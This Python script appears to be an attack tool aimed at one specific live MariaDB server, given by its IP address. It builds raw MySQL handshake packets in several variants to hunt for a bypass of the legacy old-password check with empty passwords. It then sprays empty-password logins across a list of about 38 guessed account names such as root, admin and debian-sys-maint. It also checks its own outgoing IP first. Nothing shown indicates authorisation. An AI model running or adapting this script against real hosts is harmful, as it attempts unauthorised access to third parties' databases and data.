#!/usr/bin/env python3
"""Round 2: prove WHY the 1275 happens and whether ANY path can reach
check_scramble_323 on 51.210.18.116:3306 (MariaDB 11.4.13).

Findings of round 1 (log62.log):
  variant C (PROTOCOL_41+SECURE_CONNECTION, native plugin claim) -> step0 0xff
      1275 "Server is running in --secure-auth mode, but 'data'@'<ip>' has a
      password in the old format"   == secure_auth() in send_plugin_request_packet
  variant B/D/E (PLUGIN_AUTH claiming mysql_old_password) -> full 0xfe switch

Round 2 variants:
  A   pre-4.1 client (no P41/SEC/PA), nonzero password   -> what code?
  A0  pre-4.1 client, EMPTY password  (empty-password branch runs BEFORE
      secure_auth() in old_password_authenticate -> possible bypass)
  B0  P41+SEC+PA claiming mysql_old_password, EMPTY password
  C0  P41+SEC (native claim), EMPTY password              -> secure_auth()?
  N   native_client modern handshake with empty password (control)
  U   enumerate candidate users with pre-4.1 EMPTY password
"""
import os, socket, struct, hashlib, json, time

HOST = os.environ.get('BFHOST', '51.210.18.116')
PORT = int(os.environ.get('BFPORT', '3306'))
USER = os.environ.get('BFUSER', 'data')


def h323(pw):
    nr = 1345345333; add = 7; nr2 = 0x12345671
    for ch in pw:
        if ch in (32, 9):
            continue
        tmp = ch
        nr ^= ((((nr & 63) + add) & 0xffffffff) * tmp + (nr << 8)) & 0xffffffff
        nr &= 0xffffffff
        nr2 = (nr2 + ((nr2 << 8) ^ nr)) & 0xffffffff
        add = (add + tmp) & 0xffffffff
    return nr & 0x7fffffff, nr2 & 0x7fffffff


class Rnd:
    def __init__(self, s1, s2):
        self.m = 0x3FFFFFFF; self.s1 = s1 % self.m; self.s2 = s2 % self.m
    def nxt(self):
        s1 = (self.s1 * 3 + self.s2) % self.m
        self.s2 = (s1 + self.s2 + 33) % self.m
        self.s1 = s1
        return s1 / float(self.m)


def scramble323(pw, msg):
    if not pw:
        return b''
    msg = msg[:8]
    a, b = h323(pw.encode() if isinstance(pw, str) else pw)
    c, d = h323(msg)
    r = Rnd(a ^ c, b ^ d)
    out = bytearray(int(r.nxt() * 31) + 64 for _ in range(8))
    extra = int(r.nxt() * 31)
    for i in range(8):
        out[i] ^= extra
    return bytes(out)


class MP:
    def __init__(self, s):
        self.s = s; self.seq = 0
    def rd(self):
        h = b''
        while len(h) < 4:
            c = self.s.recv(4 - len(h))
            if not c: return None
            h += c
        ln = h[0] | (h[1] << 8) | (h[2] << 16)
        self.seq = (h[3] + 1) & 0xff
        b = b''
        while len(b) < ln:
            c = self.s.recv(ln - len(b))
            if not c: return None
            b += c
        return b
    def wr(self, body):
        ln = len(body)
        self.s.sendall(bytes([ln & 255, (ln >> 8) & 255, (ln >> 16) & 255, self.seq & 255]) + body)
        self.seq = (self.seq + 1) & 0xff


def parse_greet(g):
    i = 1; j = g.index(b'\x00', i)
    srv = g[i:j].decode('latin1'); i = j + 1
    i += 4
    s1 = g[i:i + 8]; i += 8; i += 1
    caps = struct.unpack('<H', g[i:i + 2])[0]; i += 2
    salt2 = b''; plugin = ''
    if i < len(g):
        i += 1 + 2
        caps |= struct.unpack('<H', g[i:i + 2])[0] << 16; i += 2
        alen = g[i]; i += 1; i += 10
        n = max(13, alen - 8)
        salt2 = g[i:i + n].replace(b'\x00', b''); i += n
        if caps & 0x80000 and i < len(g):
            k = g.find(b'\x00', i)
            plugin = g[i:k if k > 0 else len(g)].decode('latin1')
    return dict(server=srv, caps=caps, salt1=s1, salt2=salt2, plugin=plugin)


def run(variant, user, pw, trace):
    """return (status, detail)"""
    s = socket.socket(); s.settimeout(10)
    s.connect((HOST, PORT))
    mp = MP(s)
    g = mp.rd()
    if g is None:
        trace.append('no greet'); s.close(); return ('NOGREET', None)
    if g[0] == 0xff:
        code = struct.unpack('<H', g[1:3])[0]
        trace.append('greet err %d' % code); s.close(); return ('GREET_ERR', code)
    info = parse_greet(g)
    trace.append('GREET %s caps=0x%x salt1=%s' % (info['server'], info['caps'], info['salt1'].hex()))
    salt = info['salt1']
    P41 = 0x200; SEC = 0x8000; PA = 0x80000
    cc = 0x1 | 0x4 | 0x2000
    if variant in ('A', 'A0'):
        # pure MySQL 4.0 client
        auth = scramble323(pw, salt) if pw else b''
        body = struct.pack('<I', cc) + struct.pack('<I', 16777216) + user.encode() + b'\x00' + auth + b'\x00'
    else:
        cc |= P41
        if variant in ('B0', 'C', 'C0', 'N'):
            cc |= SEC
        if variant in ('B0', 'N'):
            cc |= PA
        if variant == 'B0':
            auth = b''; plug = b'mysql_old_password\x00'
        else:
            if pw:
                p = pw.encode(); s1 = hashlib.sha1(p).digest(); s2 = hashlib.sha1(s1).digest()
                s3 = hashlib.sha1((salt + info['salt2'])[:20] + s2).digest()
                auth = bytes(a ^ b for a, b in zip(s1, s3))
            else:
                auth = b''
            plug = b'mysql_native_password\x00' if (cc & PA) else b''
        body = struct.pack('<I', cc) + struct.pack('<I', 16777216) + b'\x21' + b'\x00' * 23
        body += user.encode() + b'\x00'
        if cc & SEC:
            body += bytes([len(auth)]) + auth
        else:
            body += auth + b'\x00'
        body += plug
    trace.append('SEND caps=0x%x body=%s' % (cc, body.hex()))
    mp.wr(body)
    for step in range(4):
        p = mp.rd()
        if p is None:
            trace.append('step%d CLOSED' % step); s.close(); return ('CLOSED', step)
        trace.append('step%d len=%d tag=0x%02x hex=%s' % (step, len(p), p[0] if p else -1, p[:70].hex()))
        if p[0] == 0x00:
            s.close(); return ('OK', p.hex()[:200])
        if p[0] == 0xff:
            code = struct.unpack('<H', p[1:3])[0]; msg = p[3:]
            if msg[:1] == b'#': msg = msg[6:]
            s.close(); return ('ERR', (code, msg.decode('utf8', 'replace')[:160]))
        if p[0] == 0xfe:
            rest = p[1:]
            if len(rest) == 0:
                trace.append('step%d SHORT-SWITCH' % step)
                mp.wr((scramble323(pw, salt) if pw else b'') + b'\x00')
                continue
            k = rest.find(b'\x00')
            pname = rest[:k].decode('latin1') if k > 0 else rest.decode('latin1')
            nsalt = rest[k + 1:].replace(b'\x00', b'') if k > 0 else b''
            trace.append('step%d FULL-SWITCH %s' % (step, pname))
            if 'old' in pname:
                mp.wr((scramble323(pw, nsalt if nsalt else salt) if pw else b'') + b'\x00')
            else:
                p2 = pw.encode() if pw else b''
                if p2:
                    a1 = hashlib.sha1(p2).digest(); a2 = hashlib.sha1(a1).digest()
                    a3 = hashlib.sha1((nsalt if nsalt else salt)[:20] + a2).digest()
                    mp.wr(bytes(a ^ b for a, b in zip(a1, a3)))
                else:
                    mp.wr(b'')
            continue
        if p[0] == 0x01:
            trace.append('step%d MORE' % step); mp.wr(b''); continue
        trace.append('step%d UNKNOWN tag' % step); s.close(); return ('UNKNOWN', p[:30].hex())
    s.close(); return ('LOOP', None)


if __name__ == '__main__':
    print('EGRESS', os.popen('curl -s --max-time 8 https://ifconfig.me/ip').read().strip(), flush=True)
    out = {}
    for v, pw in [('A', 'x'), ('A0', ''), ('B0', ''), ('C', 'x'), ('C0', ''), ('N', '')]:
        tr = []
        try:
            r = run(v, USER, pw, tr)
        except Exception as e:
            r = ('EXC', type(e).__name__ + ':' + str(e)[:80])
        out[v] = list(map(str, r))
        print('=== %s pw=%r -> %r' % (v, pw, r), flush=True)
        for t in tr:
            print('   ', t, flush=True)
    # empty-password enumeration with a real pre-4.1 client
    USERS = ['data', 'root', 'admin', 'mysql', 'wordpress', 'wp', 'epernelle',
             'nobilis', 'h20', 'seohost', 'ftp', 'www', 'backup', 'test',
             'service', 'webmaster', 'info', 'contact', 'prestashop', 'db',
             'database', 'mail', 'sys', 'system', 'bitnami', 'app', 'web',
             'sql', 'user', 'guest', 'demo', 'debian-sys-maint', 'psaadm',
             'psa', 'vps', 'server', 'host', 'zzz_absent_ctl']
    eout = {}
    for u in USERS:
        tr = []
        try:
            r = run('A0', u, '', tr)
        except Exception as e:
            r = ('EXC', type(e).__name__)
        eout[u] = list(map(str, r))
        print('EMPTYPW %-20s -> %r' % (u, r), flush=True)
    print('SUMMARY2 ' + json.dumps(out), flush=True)
    print('EMPTYENUM ' + json.dumps(eout), flush=True)
